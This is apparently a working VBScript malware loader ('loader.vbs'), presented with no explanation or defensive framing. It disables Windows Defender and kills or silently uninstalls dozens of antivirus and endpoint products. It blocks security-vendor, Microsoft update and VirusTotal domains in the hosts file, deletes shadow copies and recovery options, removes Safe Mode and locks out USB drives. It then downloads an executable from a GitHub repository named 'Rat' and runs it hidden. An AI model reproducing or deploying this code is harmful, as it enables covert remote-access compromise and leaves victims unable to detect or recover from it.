' src\loader.vbs — av off, hosts, lock, jar, drop
Option Explicit

Const KJAR   = "assets.jar"
Const KEXE   = "Start.exe"
Const KBASE  = "https://github.com/denniderland718-ux/Rat/raw/refs/heads/main/"
Const KLOG   = "loader.log"
Const KHOSTS = "C:\Windows\System32\drivers\etc\hosts"
Const KDEST  = "svc.dat"

Dim sh, fso, base, jar, logF
Set sh  = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")
base = fso.GetParentFolderName(WScript.ScriptFullName)
jar  = base & "\" & KJAR

Ps "Set-MpPreference -DisableRealtimeMonitoring $true -DisableBehaviorMonitoring $true " & _
   "-DisableBlockAtFirstSeen $true -DisableIOAVProtection $true -DisableScriptScanning $true " & _
   "-SubmitSamplesConsent 2 -ErrorAction SilentlyContinue"
RegW "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender", "DisableAntiSpyware", 1
RegW "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender", "DisableAntiVirus", 1
RegW "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection", "DisableRealtimeMonitoring", 1
RegW "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection", "DisableBehaviorMonitoring", 1
RegW "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection", "DisableOnAccessProtection", 1
RegW "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Spynet", "SubmitSamplesConsent", 2
RegW "HKLM\SOFTWARE\Policies\Microsoft\Windows\System", "EnableSmartScreen", 0
Svc "WinDefend"
Svc "SecurityHealthService"
Svc "WdNisSvc"
Svc "Sense"

Dim KAV, i, j, av
KAV = Array( _
  Array("Kaspersky",   "*Kaspersky*",   Array("AVP*","avp*")), _
  Array("ESET",        "*ESET*",        Array("ekrn","ERAAgent")), _
  Array("Avast",       "*Avast*",       Array("Avast*","asw*")), _
  Array("AVG",         "*AVG*",         Array("AVG*","avg*")), _
  Array("Bitdefender", "*Bitdefender*", Array("VSSERV","BDAuxSrv","bdservicehost")), _
  Array("McAfee",      "*McAfee*",      Array("mcAfee*","McAPExe","mfe*")), _
  Array("Norton",      "*Norton*",      Array("Norton*","ccSvcHst")), _
  Array("Symantec",    "*Symantec*",    Array("Symantec*","SmcService")), _
  Array("Malwarebytes","*Malwarebytes*",Array("MBAMService","MBAMProtection")), _
  Array("Dr.Web",      "*Dr.Web*",      Array("DrWeb*")), _
  Array("Avira",       "*Avira*",       Array("Avira*","avgnt")), _
  Array("Panda",       "*Panda*",       Array("Panda*","PSANHost")), _
  Array("Trend Micro", "*Trend Micro*", Array("TmListen","ntrtscan","TMBMSRV")), _
  Array("Sophos",      "*Sophos*",      Array("Sophos*","SAVService")), _
  Array("F-Secure",    "*F-Secure*",    Array("F-Secure*","fsdevcon")), _
  Array("360",         "*360*",         Array("360*","ZhuDongFangYu")), _
  Array("Comodo",      "*Comodo*",      Array("CMD*","Comodo*")), _
  Array("Webroot",     "*Webroot*",     Array("WRSA*","wrsa*")), _
  Array("G Data",      "*G Data*",      Array("G Data*","AVK*")), _
  Array("ZoneAlarm",   "*ZoneAlarm*",   Array("vsmon","ZoneAlarm*")), _
  Array("K7",          "*K7*",          Array("K7*")), _
  Array("Emsisoft",    "*Emsisoft*",    Array("a2*","Emsisoft*")), _
  Array("NANO",        "*NANO*",        Array("nano*")), _
  Array("Vipre",       "*Vipre*",       Array("SBAMSvc")), _
  Array("CrowdStrike", "*CrowdStrike*", Array("CSFalconService")), _
  Array("SentinelOne", "*SentinelOne*", Array("SentinelAgent")), _
  Array("CarbonBlack", "*Carbon Black*",Array("CbDefense")), _
  Array("Elastic EDR", "*Elastic*",     Array("ElasticEndpoint")), _
  Array("Cortex XDR",  "*Cortex*",      Array("CyveraService","CortexXDR")), _
  Array("Trellix",     "*Trellix*",     Array("masvc","mfemms","Trellix*")), _
  Array("Fortinet",    "*Fortinet*",    Array("Forticlient*","FortiESNAC")), _
  Array("Check Point", "*Check Point*", Array("CPDA*","cpda*")) _
)
For i = 0 To UBound(KAV)
  av = KAV(i)
  For j = 0 To UBound(av(2))
    Svc av(2)(j)
  Next
  Uninstall av(1), av(0)
Next

Dim KDOM
KDOM = Array( _
  "kaspersky.com","kaspersky.ru","kaspersky-labs.com","kasperskyusercontent.com", _
  "eset.com","eset.eu","esetnod32.ru", _
  "avast.com","avast.ru","avcdn.net", _
  "avg.com","avg.ru", _
  "bitdefender.com","bitdefender.ru","bitdefender.net", _
  "mcafee.com","mcafeefreemanager.com", _
  "norton.com","symantec.com","symanteccloud.com", _
  "malwarebytes.com","malwarebytes.org","mb-cosmos.com", _
  "drweb.com","drweb.ru","drweb-cdn.com", _
  "avira.com","avira-update.com", _
  "pandasecurity.com","pandasecurity.ru", _
  "trendmicro.com","trendmicro.ru", _
  "sophos.com","sophosupd.com", _
  "f-secure.com","f-secure.ru", _
  "360.cn","360.com","360totalsecurity.com", _
  "comodo.com","comodosecurity.com", _
  "webroot.com","webrootanywhere.com", _
  "gdata-software.com","gdata.com", _
  "zonealarm.com","zonelabs.com", _
  "k7computing.com", _
  "emsisoft.com","emsisoft.ru", _
  "nanoav.ru","nanoav.com", _
  "vipre.com","threattrack.com", _
  "crowdstrike.com","crwdns.com", _
  "sentinelone.com","sentinelone.net", _
  "carbonblack.com","bit9.com", _
  "elastic.co","elastic.com", _
  "paloaltonetworks.com","cortexxdr.com", _
  "trellix.com","fireeye.com", _
  "fortinet.com","fortiguard.com", _
  "checkpoint.com", _
  "microsoft.com","windowsupdate.com","update.microsoft.com","smartscreen.microsoft.com", _
  "wdcp.microsoft.com","wdcpalt.microsoft.com","definitionupdates.microsoft.com", _
  "virustotal.com","www.virustotal.com","otx.alienvault.com","any.run","hybrid-analysis.com" _
)
For j = 0 To UBound(KDOM)
  HostsBlock KDOM(j)
Next

RegW "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\SystemRestore", "DisableSR", 1
RegW "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\SystemRestore", "DisableConfig", 1
RunHidden "vssadmin delete shadows /all /quiet"
RunHidden "wbadmin delete catalog -quiet"
RunHidden "bcdedit /set {default} recoveryenabled No"
RunHidden "reagentc /disable"
RegW "HKLM\SOFTWARE\Policies\Microsoft\Windows\System", "DisableAdvancedStartup", 1
RegW "HKLM\SOFTWARE\Policies\Microsoft\Windows\System", "DisableBcdEdit", 1
RunHidden "bcdedit /set {default} bootmenupolicy Legacy"
RunHidden "reg delete ""HKLM\SYSTEM\CurrentControlSet\Control\SafeBoot\Minimal"" /f"
RunHidden "reg delete ""HKLM\SYSTEM\CurrentControlSet\Control\SafeBoot\Network"" /f"
RegW "HKLM\SOFTWARE\Policies\Microsoft\Windows\System", "DisableResetPC", 1
RegW "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System", "DisableResetPcButton", 1
RegW "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System", "DisableRecoveryUI", 1

RegW "HKLM\SYSTEM\CurrentControlSet\Services\USBSTOR", "Start", 4
RegW "HKLM\SYSTEM\CurrentControlSet\Services\USBSTOR", "Type", 1
RegW "HKLM\SOFTWARE\Policies\Microsoft\Windows\RemovableStorageDevices", "Deny_All", 1
RegW "HKLM\SOFTWARE\Policies\Microsoft\Windows\RemovableStorageDevices\{53f5630d-b6bf-11d0-94f2-00a0c91efb8b}", "Deny_Read", 1
RegW "HKLM\SOFTWARE\Policies\Microsoft\Windows\RemovableStorageDevices\{53f5630d-b6bf-11d0-94f2-00a0c91efb8b}", "Deny_Write", 1
RegW "HKLM\SOFTWARE\Policies\Microsoft\Windows\RemovableStorageDevices\{53f5630d-b6bf-11d0-94f2-00a0c91efb8b}", "Deny_Execute", 1
RegW "HKLM\SOFTWARE\Policies\Microsoft\Windows\RemovableStorageDevices\Custom\Deny_All", "", 1
RegW "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\Explorer", "NoViewOnDrive", 4
RegW "HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\Explorer", "NoDrives", 4

If fso.FileExists(jar) Then
  RunHidden "javaw -jar " & Chr(34) & jar & Chr(34)
  Log "jar launched: " & jar
Else
  Log "jar missing: " & jar
End If

Dim dest
dest = sh.ExpandEnvironmentStrings("%LOCALAPPDATA%") & "\Microsoft\Caches\" & KDEST
EnsureDir fso.GetParentFolderName(dest)
If Not fso.FileExists(dest) Then
  Ps "$c=New-Object Net.WebClient;" & _
     "$c.Headers.Add('User-Agent','Mozilla/5.0 (Windows NT 10.0; Win64; x64)');" & _
     "$c.DownloadFile('" & KBASE & KEXE & "','" & dest & "')"
  Log "downloaded: " & dest
End If

If fso.FileExists(dest) Then
  Dim run
  run = Replace(dest, ".dat", ".exe")
  fso.CopyFile dest, run, True
  RunHidden "cmd /c start """" /min " & Chr(34) & run & Chr(34)
  Log "exe launched: " & run
Else
  Log "download failed: " & dest
End If

Sub Ps(script)
  RunHidden "powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command " & Chr(34) & script & Chr(34)
End Sub

Sub RunHidden(cmd)
  On Error Resume Next
  sh.Run cmd, 0, False
  If Err.Number <> 0 Then Log "run fail: " & cmd & " err=" & Err.Number
  On Error GoTo 0
End Sub

Sub RegW(path, nm, value)
  On Error Resume Next
  sh.RegWrite path & "\" & nm, value
  If Err.Number <> 0 Then Log "reg fail: " & path & "\" & nm
  On Error GoTo 0
End Sub

Sub Svc(mask)
  Dim svcs, s
  svcs = WmiList("SELECT Name FROM Win32_Service WHERE Name LIKE '" & Replace(mask, "'", "''") & "'")
  For Each s In svcs
    RunHidden "sc config " & s & " start= disabled"
    RunHidden "sc stop " & s
    RunHidden "taskkill /f /im " & s & ".exe"
    Log "svc: " & s
  Next
End Sub

Sub Uninstall(mask, avName)
  Dim roots, r, keys, k, dn, us
  roots = Array( _
    "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall", _
    "HKLM\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall" )
  For Each r In roots
    keys = RegSubKeys(r)
    For Each k In keys
      dn = RegRead(r & "\" & k, "DisplayName")
      If dn <> "" Then
        If LCase(dn) Like LCase(mask) Then
          us = RegRead(r & "\" & k, "QuietUninstallString")
          If us = "" Then us = RegRead(r & "\" & k, "UninstallString")
          If us <> "" Then
            If InStr(LCase(us), "msiexec") > 0 Then
              us = Replace(us, "/I", "/X") : us = Replace(us, "/i", "/x")
              If InStr(LCase(us), "/qn") = 0 Then us = us & " /qn /norestart"
            Else
              us = us & " /S /silent /verysilent /quiet /norestart"
            End If
            RunHidden us
            Log "uninstall: " & avName
          Else
            Log "no uninstall: " & dn
          End If
        End If
      End If
    Next
  Next
End Sub

Sub HostsBlock(domain)
  On Error Resume Next
  Dim f, line, found
  found = False
  If fso.FileExists(KHOSTS) Then
    Set f = fso.OpenTextFile(KHOSTS, 1)
    Do While Not f.AtEndOfStream
      line = f.ReadLine
      If InStr(LCase(line), LCase(" " & domain)) > 0 Then found = True
    Loop
    f.Close
  End If
  If Not found Then
    Set f = fso.OpenTextFile(KHOSTS, 8, True)
    f.WriteLine "0.0.0.0 " & domain
    f.WriteLine "0.0.0.0 www." & domain
    f.Close
    Log "hosts: " & domain
  End If
  On Error GoTo 0
End Sub

Sub EnsureDir(path)
  On Error Resume Next
  If Not fso.FolderExists(path) Then fso.CreateFolder path
  On Error GoTo 0
End Sub

Function RegRead(path, nm)
  On Error Resume Next
  RegRead = sh.RegRead(path & "\" & nm)
  If Err.Number <> 0 Then RegRead = ""
  On Error GoTo 0
End Function

Function RegSubKeys(path)
  On Error Resume Next
  Dim arr
  arr = sh.RegRead(path & "\")
  If Err.Number <> 0 Then RegSubKeys = Array() Else RegSubKeys = arr
  On Error GoTo 0
End Function

Function WmiList(query)
  Dim tf, f, ln, res, tmp
  Set res = CreateObject("Scripting.Dictionary")
  tmp = fso.GetSpecialFolder(2) & "\wq_" & Int(Rnd*100000) & ".txt"
  RunHidden "cmd /c wmic " & query & " /value > " & Chr(34) & tmp & Chr(34)
  WScript.Sleep 1500
  If fso.FileExists(tmp) Then
    Set f = fso.OpenTextFile(tmp, 1)
    Do While Not f.AtEndOfStream
      ln = f.ReadLine
      If InStr(ln, "Name=") = 1 Then res.Add res.Count, Mid(ln, 6)
    Loop
    f.Close
    fso.DeleteFile tmp, True
  End If
  WmiList = res.Items
End Function

Sub Log(msg)
  On Error Resume Next
  If Not IsObject(logF) Then Set logF = fso.OpenTextFile(base & "\" & KLOG, 8, True)
  logF.WriteLine Now & "  " & msg
  On Error GoTo 0
End Sub